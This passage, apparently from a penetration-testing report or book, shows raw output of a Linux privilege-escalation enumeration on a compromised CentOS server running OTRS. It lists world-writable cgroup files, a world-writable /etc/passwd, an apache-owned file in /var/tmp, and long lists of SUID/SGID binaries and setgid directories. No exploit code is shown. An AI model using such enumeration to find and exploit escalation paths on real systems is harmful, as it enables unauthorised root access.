  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/user.slice/user-1004.slice/session-
2.scope/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/user.slice/user-
1004.slice/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/user.slice/cgroup.event_control
  --w--w--w- 1 root root 0 Apr 9 14:57 /sys/fs/cgroup/systemd/system.slice/proc-sys-fs-
binfmt_misc.mount/cgroup.event_control
  --w--w--w- 1 root root 0 Apr 9 14:30 /sys/fs/cgroup/systemd/system.slice/run-user-
0.mount/cgroup.event_control
  --w--w--w- 1 root root 0 Apr 9 13:49 /sys/fs/cgroup/systemd/system.slice/run-user-
1004.mount/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016
/sys/fs/cgroup/systemd/system.slice/network.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016
/sys/fs/cgroup/systemd/system.slice/httpd.service/cgroup.event_control

## Page 180

--w--w--w- 1 root root 0 May 7 2016
/sys/fs/cgroup/systemd/system.slice/mariadb.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016
/sys/fs/cgroup/systemd/system.slice/nginx.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016
/sys/fs/cgroup/systemd/system.slice/sshd.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016
/sys/fs/cgroup/systemd/system.slice/tuned.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016
/sys/fs/cgroup/systemd/system.slice/postfix.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016
/sys/fs/cgroup/systemd/system.slice/polkit.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016
/sys/fs/cgroup/systemd/system.slice/wpa_supplicant.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016
/sys/fs/cgroup/systemd/system.slice/NetworkManager.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/rhel-
dmesg.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/systemd-user-
sessions.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016
/sys/fs/cgroup/systemd/system.slice/crond.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/systemd-update-
utmp.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016
/sys/fs/cgroup/systemd/system.slice/vmtoolsd.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016
/sys/fs/cgroup/systemd/system.slice/dbus.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016
/sys/fs/cgroup/systemd/system.slice/rsyslog.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016
/sys/fs/cgroup/systemd/system.slice/firewalld.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/systemd-
logind.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/systemd-tmpfiles-
setup.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016
/sys/fs/cgroup/systemd/system.slice/auditd.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/rhel-import-
state.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/dev-
dm\x2d1.swap/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/dev-disk-by\x2duuid-
054ffeaa\x2da3e0\x2d4224\x2d873a\x2d09f2f3637e32.swap/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/dev-disk-by\x2did-
dm\x2duuid\x2dLVM\x2dhRG2tGhHAcnZ4w9h1RDIoPb5G5ACnTj9x3RTERI39lAktgPYJ1cQ5CfM7scfT
ew4.swap/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/dev-centos-
swap.swap/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/dev-disk-by\x2did-
dm\x2dname\x2dcentos\x2dswap.swap/cgroup.event_control

## Page 181

--w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/dev-mapper-
centos\x2dswap.swap/cgroup.event_control
   --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/lvm2-
monitor.service/cgroup.event_control
   --w--w--w- 1 root root 0 May 7 2016
/sys/fs/cgroup/systemd/system.slice/boot.mount/cgroup.event_control
   --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/systemd-udev-
trigger.service/cgroup.event_control
   --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/system-
lvm2\x2dpvscan.slice/cgroup.event_control
   --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/systemd-tmpfiles-
setup-dev.service/cgroup.event_control
   --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/rhel-
readonly.service/cgroup.event_control
   --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/systemd-
udevd.service/cgroup.event_control
   --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/lvm2-
lvmetad.service/cgroup.event_control
   --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/systemd-random-
seed.service/cgroup.event_control
   --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/systemd-journal-
flush.service/cgroup.event_control
   --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/systemd-remount-
fs.service/cgroup.event_control
   --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/kmod-static-
nodes.service/cgroup.event_control
   --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/systemd-
sysctl.service/cgroup.event_control
   --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/-
.mount/cgroup.event_control
   --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/systemd-vconsole-
setup.service/cgroup.event_control
   --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/systemd-fsck-
root.service/cgroup.event_control
   --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/sys-kernel-
config.mount/cgroup.event_control
   --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/sys-kernel-
debug.mount/cgroup.event_control
   --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/dev-
hugepages.mount/cgroup.event_control
   --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/system-
getty.slice/getty@tty1.service/cgroup.event_control
   --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/system-
getty.slice/cgroup.event_control
   --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/dev-
mqueue.mount/cgroup.event_control
   --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/systemd-
journald.service/cgroup.event_control
   --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/cgroup.event_control
   --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/cgroup.event_control
   -rwxrwxrwx. 1 root root 1306 Apr 9 23:00 /etc/passwd

## Page 182

----rwxrwx 1 apache apache 7944 Apr 9 22:36 /var/tmp/9545

[+] Checking if root's home folder is accessible

[+] SUID/SGID Files and Directories
  drwxr-sr-x 3 root systemd-journal 60 May 7 2016 /run/log/journal
  drwxr-s---+ 2 root systemd-journal 80 Apr 9 13:35
/run/log/journal/c4e2ab235f34435d8f2c6b96da7807e5
  -r-xr-sr-x. 1 root tty 15344 Jun 10 2014 /usr/bin/wall
  -rwxr-sr-x. 1 root tty 19536 Nov 20 2015 /usr/bin/write
  -rwsr-xr-x. 1 root root 64200 Mar 6 2015 /usr/bin/chage
  -rwsr-xr-x. 1 root root 78168 Mar 6 2015 /usr/bin/gpasswd
  -rwsr-xr-x. 1 root root 41752 Mar 6 2015 /usr/bin/newgrp
  -rwsr-xr-x. 1 root root 44232 Nov 20 2015 /usr/bin/mount
  -rws--x--x. 1 root root 23960 Nov 20 2015 /usr/bin/chfn
  -rws--x--x. 1 root root 23856 Nov 20 2015 /usr/bin/chsh
  -rwsr-xr-x. 1 root root 32072 Nov 20 2015 /usr/bin/su
  -rwsr-xr-x. 1 root root 31960 Nov 20 2015 /usr/bin/umount
  -rwsr-xr-x. 1 root root 27656 Jun 9 2014 /usr/bin/pkexec
  -rwsr-xr-x. 1 root root 57544 Jul 27 2015 /usr/bin/crontab
  ---s--x--x. 1 root root 130720 Nov 20 2015 /usr/bin/sudo
  ---x--s--x. 1 root nobody 306304 Jan 14 2016 /usr/bin/ssh-agent
  -rwsr-xr-x. 1 root root 27832 Jun 10 2014 /usr/bin/passwd
  -rwsr-xr-x. 1 root root 11208 Aug 18 2015 /usr/sbin/pam_timestamp_check
  -rwsr-xr-x. 1 root root 36264 Aug 18 2015 /usr/sbin/unix_chkpwd
  -rwxr-sr-x. 1 root root 11208 Nov 20 2015 /usr/sbin/netreport
  -rwsr-xr-x. 1 root root 11272 Nov 20 2015 /usr/sbin/usernetctl
  -rwxr-sr-x. 1 root postdrop 218552 Jun 10 2014 /usr/sbin/postdrop
  -rwxr-sr-x. 1 root postdrop 259992 Jun 10 2014 /usr/sbin/postqueue
  -rwsr-xr-x. 1 root root 15416 Jun 9 2014 /usr/lib/polkit-1/polkit-agent-helper-1
  -r-sr-xr-x 1 root root 9532 Feb 5 2016 /usr/lib/vmware-tools/bin32/vmware-user-suid-wrapper
  -r-sr-xr-x 1 root root 10224 Feb 5 2016 /usr/lib/vmware-tools/bin64/vmware-user-suid-wrapper
  -rwsr-x---. 1 root dbus 318392 Nov 20 2015 /usr/lib64/dbus-1/dbus-daemon-launch-helper
  -rwx--s--x. 1 root utmp 11192 Jun 10 2014 /usr/libexec/utempter/utempter
  ---x--s--x. 1 root ssh_keys 461416 Jan 14 2016 /usr/libexec/openssh/ssh-keysign
  drwxrwsr-x. 4 otrs apache 4096 Apr 9 13:35 /opt/otrs/bin
  drwxrwsr-x. 2 otrs apache 104 Feb 5 2016 /opt/otrs/bin/fcgi-bin
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/bin/cgi-bin
  drwxrwsr-x. 2 otrs apache 19 Feb 5 2016 /opt/otrs/Custom
  drwxrwsr-x. 3 otrs apache 41 Feb 5 2016 /opt/otrs/doc
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/doc/sample_mails
  drwxrwsr-x. 3 otrs apache 17 Feb 5 2016 /opt/otrs/i18n
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/i18n/otrs
  drwxrwsr-x. 9 otrs apache 4096 Apr 9 13:35 /opt/otrs/Kernel
  drwxrwsr-x. 3 otrs apache 36 Feb 5 2016 /opt/otrs/Kernel/Config
  drwxrwsr-x. 2 otrs apache 4096 Apr 9 20:26 /opt/otrs/Kernel/Config/Files
  drwxrwsr-x. 5 otrs apache 42 Apr 9 13:35 /opt/otrs/Kernel/Output
  drwxrwsr-x. 2 otrs apache 26 Feb 5 2016 /opt/otrs/Kernel/Output/PDF
  drwxrwsr-x. 25 otrs apache 4096 Apr 9 13:35 /opt/otrs/Kernel/Output/HTML
  drwxrwsr-x. 2 otrs apache 23 Feb 5 2016 /opt/otrs/Kernel/Output/HTML/ServicePreferences
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/Output/HTML/Preferences

## Page 183

drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/Output/HTML/Layout
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/Output/HTML/NavBar
  drwxrwsr-x. 2 otrs apache 20 Feb 5 2016 /opt/otrs/Kernel/Output/HTML/TicketOverviewMenu
  drwxrwsr-x. 2 otrs apache 54 Feb 5 2016 /opt/otrs/Kernel/Output/HTML/TicketOverview
  drwxrwsr-x. 2 otrs apache 23 Feb 5 2016 /opt/otrs/Kernel/Output/HTML/QueuePreferences
  drwxrwsr-x. 2 otrs apache 23 Feb 5 2016 /opt/otrs/Kernel/Output/HTML/SLAPreferences
  drwxrwsr-x. 2 otrs apache 35 Feb 5 2016 /opt/otrs/Kernel/Output/HTML/ArticleCompose
  drwxrwsr-x. 2 otrs apache 44 Feb 5 2016 /opt/otrs/Kernel/Output/HTML/ArticleAttachment
  drwxrwsr-x. 2 otrs apache 20 Feb 5 2016 /opt/otrs/Kernel/Output/HTML/TicketBulk
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/Output/HTML/TicketMenu
  drwxrwsr-x. 2 otrs apache 37 Feb 5 2016 /opt/otrs/Kernel/Output/HTML/FilterText
  drwxrwsr-x. 2 otrs apache 22 Feb 5 2016 /opt/otrs/Kernel/Output/HTML/LinkObject
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/Output/HTML/Notification
  drwxrwsr-x. 2 otrs apache 37 Feb 5 2016 /opt/otrs/Kernel/Output/HTML/CustomerNewTicket
  drwxrwsr-x. 2 otrs apache 20 Feb 5 2016 /opt/otrs/Kernel/Output/HTML/Statistics
  drwxrwsr-x. 3 otrs apache 21 Feb 5 2016 /opt/otrs/Kernel/Output/HTML/Templates
  drwxrwsr-x. 5 otrs apache 12288 Feb 5 2016
/opt/otrs/Kernel/Output/HTML/Templates/Standard
  drwxrwsr-x. 3 otrs apache 18 Feb 5 2016
/opt/otrs/Kernel/Output/HTML/Templates/Standard/NotificationEvent
  drwxrwsr-x. 2 otrs apache 44 Feb 5 2016
/opt/otrs/Kernel/Output/HTML/Templates/Standard/NotificationEvent/Email
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016
/opt/otrs/Kernel/Output/HTML/Templates/Standard/ProcessManagement
  drwxrwsr-x. 3 otrs apache 4096 Feb 5 2016
/opt/otrs/Kernel/Output/HTML/Templates/Standard/Statistics
  drwxrwsr-x. 2 otrs apache 18 Feb 5 2016
/opt/otrs/Kernel/Output/HTML/Templates/Standard/Statistics/StatsResultRender
  drwxrwsr-x. 2 otrs apache 46 Feb 5 2016 /opt/otrs/Kernel/Output/HTML/CustomerUser
  drwxrwsr-x. 2 otrs apache 80 Feb 5 2016 /opt/otrs/Kernel/Output/HTML/HeaderMeta
  drwxrwsr-x. 2 otrs apache 34 Feb 5 2016 /opt/otrs/Kernel/Output/HTML/ArticleCheck
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/Output/HTML/Dashboard
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/Output/HTML/ToolBar
  drwxrwsr-x. 3 otrs apache 55 Feb 5 2016 /opt/otrs/Kernel/Output/Template
  drwxrwsr-x. 2 otrs apache 20 Feb 5 2016 /opt/otrs/Kernel/Output/Template/Plugin
  drwxrwsr-x. 35 otrs apache 4096 Apr 9 13:35 /opt/otrs/Kernel/System
  drwxrwsr-x. 2 otrs apache 72 Feb 5 2016 /opt/otrs/Kernel/System/DB
  drwxrwsr-x. 3 otrs apache 15 Feb 5 2016 /opt/otrs/Kernel/System/ACL
  drwxrwsr-x. 2 otrs apache 19 Feb 5 2016 /opt/otrs/Kernel/System/ACL/DB
  drwxrwsr-x. 2 otrs apache 36 Feb 5 2016 /opt/otrs/Kernel/System/Log
  drwxrwsr-x. 2 otrs apache 29 Feb 5 2016 /opt/otrs/Kernel/System/SLA
  drwxrwsr-x. 3 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/System/Web
  drwxrwsr-x. 2 otrs apache 30 Feb 5 2016 /opt/otrs/Kernel/System/Web/UploadCache
  drwxrwsr-x. 4 otrs apache 98 Feb 5 2016 /opt/otrs/Kernel/System/Auth
  drwxrwsr-x. 2 otrs apache 20 Feb 5 2016 /opt/otrs/Kernel/System/Auth/Sync
  drwxrwsr-x. 2 otrs apache 35 Feb 5 2016 /opt/otrs/Kernel/System/Auth/TwoFactor
  drwxrwsr-x. 3 otrs apache 30 Feb 5 2016 /opt/otrs/Kernel/System/CustomerCompany
  drwxrwsr-x. 2 otrs apache 56 Feb 5 2016 /opt/otrs/Kernel/System/CustomerCompany/Event
  drwxrwsr-x. 3 otrs apache 24 Feb 5 2016 /opt/otrs/Kernel/System/User
  drwxrwsr-x. 2 otrs apache 18 Feb 5 2016 /opt/otrs/Kernel/System/User/Preferences
  drwxrwsr-x. 3 otrs apache 67 Feb 5 2016 /opt/otrs/Kernel/System/Daemon

## Page 184

drwxrwsr-x. 3 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/System/Daemon/DaemonModules
  drwxrwsr-x. 2 otrs apache 98 Feb 5 2016
/opt/otrs/Kernel/System/Daemon/DaemonModules/SchedulerTaskWorker
  drwxrwsr-x. 3 otrs apache 18 Feb 5 2016 /opt/otrs/Kernel/System/Package
  drwxrwsr-x. 2 otrs apache 31 Feb 5 2016 /opt/otrs/Kernel/System/Package/Event
  drwxrwsr-x. 2 otrs apache 98 Feb 5 2016 /opt/otrs/Kernel/System/MailAccount
  drwxrwsr-x. 2 otrs apache 28 Feb 5 2016 /opt/otrs/Kernel/System/Cache
  drwxrwsr-x. 2 otrs apache 34 Feb 5 2016 /opt/otrs/Kernel/System/Crypt
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/System/Email
  drwxrwsr-x. 3 otrs apache 41 Feb 5 2016 /opt/otrs/Kernel/System/Queue
  drwxrwsr-x. 2 otrs apache 39 Feb 5 2016 /opt/otrs/Kernel/System/Queue/Event
  drwxrwsr-x. 4 otrs apache 33 Feb 5 2016 /opt/otrs/Kernel/System/Stats
  drwxrwsr-x. 2 otrs apache 27 Feb 5 2016 /opt/otrs/Kernel/System/Stats/Static
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/System/Stats/Dynamic
  drwxrwsr-x. 9 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/System/Ticket
  drwxrwsr-x. 2 otrs apache 44 Feb 5 2016 /opt/otrs/Kernel/System/Ticket/Acl
  drwxrwsr-x. 2 otrs apache 43 Feb 5 2016 /opt/otrs/Kernel/System/Ticket/ArticleSearchIndex
  drwxrwsr-x. 3 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/System/Ticket/Event
  drwxrwsr-x. 3 otrs apache 22 Feb 5 2016
/opt/otrs/Kernel/System/Ticket/Event/NotificationEvent
  drwxrwsr-x. 2 otrs apache 35 Feb 5 2016
/opt/otrs/Kernel/System/Ticket/Event/NotificationEvent/Transport
  drwxrwsr-x. 2 otrs apache 81 Feb 5 2016 /opt/otrs/Kernel/System/Ticket/Number
  drwxrwsr-x. 2 otrs apache 43 Feb 5 2016 /opt/otrs/Kernel/System/Ticket/IndexAccelerator
  drwxrwsr-x. 2 otrs apache 94 Feb 5 2016 /opt/otrs/Kernel/System/Ticket/Permission
  drwxrwsr-x. 2 otrs apache 80 Feb 5 2016 /opt/otrs/Kernel/System/Ticket/CustomerPermission
  drwxrwsr-x. 5 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/System/ProcessManagement
  drwxrwsr-x. 3 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/System/ProcessManagement/DB
  drwxrwsr-x. 2 otrs apache 21 Feb 5 2016
/opt/otrs/Kernel/System/ProcessManagement/DB/Process
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016
/opt/otrs/Kernel/System/ProcessManagement/TransitionAction
  drwxrwsr-x. 2 otrs apache 28 Feb 5 2016
/opt/otrs/Kernel/System/ProcessManagement/TransitionValidation
  drwxrwsr-x. 3 otrs apache 20 Feb 5 2016 /opt/otrs/Kernel/System/CloudService
  drwxrwsr-x. 2 otrs apache 42 Feb 5 2016 /opt/otrs/Kernel/System/CloudService/Backend
  drwxrwsr-x. 5 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/System/PostMaster
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/System/PostMaster/Filter
  drwxrwsr-x. 2 otrs apache 30 Feb 5 2016 /opt/otrs/Kernel/System/PostMaster/LoopProtection
  drwxrwsr-x. 2 otrs apache 96 Feb 5 2016 /opt/otrs/Kernel/System/PostMaster/FollowUpCheck
  drwxrwsr-x. 3 otrs apache 67 Feb 5 2016 /opt/otrs/Kernel/System/Console
  drwxrwsr-x. 6 otrs apache 83 Feb 5 2016 /opt/otrs/Kernel/System/Console/Command
  drwxrwsr-x. 6 otrs apache 58 Feb 5 2016 /opt/otrs/Kernel/System/Console/Command/Dev
  drwxrwsr-x. 3 otrs apache 53 Feb 5 2016 /opt/otrs/Kernel/System/Console/Command/Dev/Code
  drwxrwsr-x. 4 otrs apache 66 Feb 5 2016
/opt/otrs/Kernel/System/Console/Command/Dev/Code/Generate
  drwxrwsr-x. 2 otrs apache 63 Feb 5 2016
/opt/otrs/Kernel/System/Console/Command/Dev/Code/Generate/ConsoleCommand
  drwxrwsr-x. 3 otrs apache 37 Feb 5 2016
/opt/otrs/Kernel/System/Console/Command/Dev/Code/Generate/UnitTest

## Page 185

drwxrwsr-x. 2 otrs apache 27 Feb 5 2016
/opt/otrs/Kernel/System/Console/Command/Dev/Code/Generate/UnitTest/Backend
  drwxrwsr-x. 2 otrs apache 46 Feb 5 2016
/opt/otrs/Kernel/System/Console/Command/Dev/Package
  drwxrwsr-x. 4 otrs apache 4096 Feb 5 2016
/opt/otrs/Kernel/System/Console/Command/Dev/Tools
  drwxrwsr-x. 2 otrs apache 22 Feb 5 2016
/opt/otrs/Kernel/System/Console/Command/Dev/Tools/Migrate
  drwxrwsr-x. 2 otrs apache 69 Feb 5 2016
/opt/otrs/Kernel/System/Console/Command/Dev/Tools/Database
  drwxrwsr-x. 2 otrs apache 19 Feb 5 2016
/opt/otrs/Kernel/System/Console/Command/Dev/UnitTest
  drwxrwsr-x. 15 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/System/Console/Command/Admin
  drwxrwsr-x. 2 otrs apache 19 Feb 5 2016
/opt/otrs/Kernel/System/Console/Command/Admin/CustomerCompany
  drwxrwsr-x. 2 otrs apache 37 Feb 5 2016
/opt/otrs/Kernel/System/Console/Command/Admin/Role
  drwxrwsr-x. 2 otrs apache 40 Feb 5 2016
/opt/otrs/Kernel/System/Console/Command/Admin/User
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016
/opt/otrs/Kernel/System/Console/Command/Admin/Package
  drwxrwsr-x. 2 otrs apache 77 Feb 5 2016
/opt/otrs/Kernel/System/Console/Command/Admin/Group
  drwxrwsr-x. 2 otrs apache 19 Feb 5 2016
/opt/otrs/Kernel/System/Console/Command/Admin/Queue
  drwxrwsr-x. 2 otrs apache 29 Feb 5 2016
/opt/otrs/Kernel/System/Console/Command/Admin/Article
  drwxrwsr-x. 2 otrs apache 19 Feb 5 2016
/opt/otrs/Kernel/System/Console/Command/Admin/TicketType
  drwxrwsr-x. 2 otrs apache 19 Feb 5 2016
/opt/otrs/Kernel/System/Console/Command/Admin/Service
  drwxrwsr-x. 2 otrs apache 40 Feb 5 2016
/opt/otrs/Kernel/System/Console/Command/Admin/CustomerUser
  drwxrwsr-x. 2 otrs apache 79 Feb 5 2016
/opt/otrs/Kernel/System/Console/Command/Admin/WebService
  drwxrwsr-x. 2 otrs apache 19 Feb 5 2016
/opt/otrs/Kernel/System/Console/Command/Admin/SystemAddress
  drwxrwsr-x. 2 otrs apache 25 Feb 5 2016
/opt/otrs/Kernel/System/Console/Command/Admin/StandardTemplate
  drwxrwsr-x. 18 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/System/Console/Command/Maint
  drwxrwsr-x. 2 otrs apache 37 Feb 5 2016
/opt/otrs/Kernel/System/Console/Command/Maint/Daemon
  drwxrwsr-x. 2 otrs apache 37 Feb 5 2016
/opt/otrs/Kernel/System/Console/Command/Maint/Config
  drwxrwsr-x. 2 otrs apache 22 Feb 5 2016
/opt/otrs/Kernel/System/Console/Command/Maint/Cache
  drwxrwsr-x. 2 otrs apache 27 Feb 5 2016
/opt/otrs/Kernel/System/Console/Command/Maint/SMIME
  drwxrwsr-x. 3 otrs apache 40 Feb 5 2016
/opt/otrs/Kernel/System/Console/Command/Maint/Stats

## Page 186

drwxrwsr-x. 2 otrs apache 24 Feb 5 2016
/opt/otrs/Kernel/System/Console/Command/Maint/Stats/Dashboard
  drwxrwsr-x. 2 otrs apache 51 Feb 5 2016
/opt/otrs/Kernel/System/Console/Command/Maint/Loader
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016
/opt/otrs/Kernel/System/Console/Command/Maint/Ticket
  drwxrwsr-x. 2 otrs apache 75 Feb 5 2016
/opt/otrs/Kernel/System/Console/Command/Maint/PostMaster
  drwxrwsr-x. 2 otrs apache 26 Feb 5 2016
/opt/otrs/Kernel/System/Console/Command/Maint/Registration
  drwxrwsr-x. 2 otrs apache 86 Feb 5 2016
/opt/otrs/Kernel/System/Console/Command/Maint/Session
  drwxrwsr-x. 2 otrs apache 31 Feb 5 2016
/opt/otrs/Kernel/System/Console/Command/Maint/CloudServices
  drwxrwsr-x. 2 otrs apache 19 Feb 5 2016
/opt/otrs/Kernel/System/Console/Command/Maint/GenericAgent
  drwxrwsr-x. 3 otrs apache 56 Feb 5 2016
/opt/otrs/Kernel/System/Console/Command/Maint/Database
  drwxrwsr-x. 2 otrs apache 31 Feb 5 2016
/opt/otrs/Kernel/System/Console/Command/Maint/Database/MySQL
  drwxrwsr-x. 2 otrs apache 35 Feb 5 2016
/opt/otrs/Kernel/System/Console/Command/Maint/SupportData
  drwxrwsr-x. 2 otrs apache 24 Feb 5 2016
/opt/otrs/Kernel/System/Console/Command/Maint/SupportBundle
  drwxrwsr-x. 2 otrs apache 59 Feb 5 2016
/opt/otrs/Kernel/System/Console/Command/Maint/OTRSBusiness
  drwxrwsr-x. 2 otrs apache 30 Feb 5 2016 /opt/otrs/Kernel/System/Console/Command/Internal
  drwxrwsr-x. 2 otrs apache 78 Feb 5 2016 /opt/otrs/Kernel/System/SysConfig
  drwxrwsr-x. 2 otrs apache 22 Feb 5 2016 /opt/otrs/Kernel/System/LinkObject
  drwxrwsr-x. 2 otrs apache 29 Feb 5 2016 /opt/otrs/Kernel/System/Service
  drwxrwsr-x. 4 otrs apache 53 Feb 5 2016 /opt/otrs/Kernel/System/DynamicField
  drwxrwsr-x. 3 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/System/DynamicField/Driver
  drwxrwsr-x. 2 otrs apache 45 Feb 5 2016
/opt/otrs/Kernel/System/DynamicField/Driver/ProcessManagement
  drwxrwsr-x. 2 otrs apache 39 Feb 5 2016 /opt/otrs/Kernel/System/DynamicField/ObjectType
  drwxrwsr-x. 3 otrs apache 87 Feb 5 2016 /opt/otrs/Kernel/System/CustomerAuth
  drwxrwsr-x. 2 otrs apache 35 Feb 5 2016 /opt/otrs/Kernel/System/CustomerAuth/TwoFactor
  drwxrwsr-x. 4 otrs apache 62 Feb 5 2016 /opt/otrs/Kernel/System/CustomerUser
  drwxrwsr-x. 2 otrs apache 18 Feb 5 2016 /opt/otrs/Kernel/System/CustomerUser/Preferences
  drwxrwsr-x. 2 otrs apache 86 Feb 5 2016 /opt/otrs/Kernel/System/CustomerUser/Event
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/System/GenericAgent
  drwxrwsr-x. 2 otrs apache 40 Feb 5 2016 /opt/otrs/Kernel/System/UnitTest
  drwxrwsr-x. 4 otrs apache 92 Feb 5 2016 /opt/otrs/Kernel/System/SupportDataCollector
  drwxrwsr-x. 6 otrs apache 57 Feb 5 2016 /opt/otrs/Kernel/System/SupportDataCollector/Plugin
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016
/opt/otrs/Kernel/System/SupportDataCollector/Plugin/OS
  drwxrwsr-x. 3 otrs apache 4096 Feb 5 2016
/opt/otrs/Kernel/System/SupportDataCollector/Plugin/OTRS
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016
/opt/otrs/Kernel/System/SupportDataCollector/Plugin/OTRS/Ticket

## Page 187

drwxrwsr-x. 4 otrs apache 76 Feb 5 2016
/opt/otrs/Kernel/System/SupportDataCollector/Plugin/Webserver
   drwxrwsr-x. 2 otrs apache 27 Feb 5 2016
/opt/otrs/Kernel/System/SupportDataCollector/Plugin/Webserver/IIS
   drwxrwsr-x. 2 otrs apache 68 Feb 5 2016
/opt/otrs/Kernel/System/SupportDataCollector/Plugin/Webserver/Apache
   drwxrwsr-x. 6 otrs apache 83 Feb 5 2016
/opt/otrs/Kernel/System/SupportDataCollector/Plugin/Database
   drwxrwsr-x. 2 otrs apache 37 Feb 5 2016
/opt/otrs/Kernel/System/SupportDataCollector/Plugin/Database/mssql
   drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016
/opt/otrs/Kernel/System/SupportDataCollector/Plugin/Database/mysql
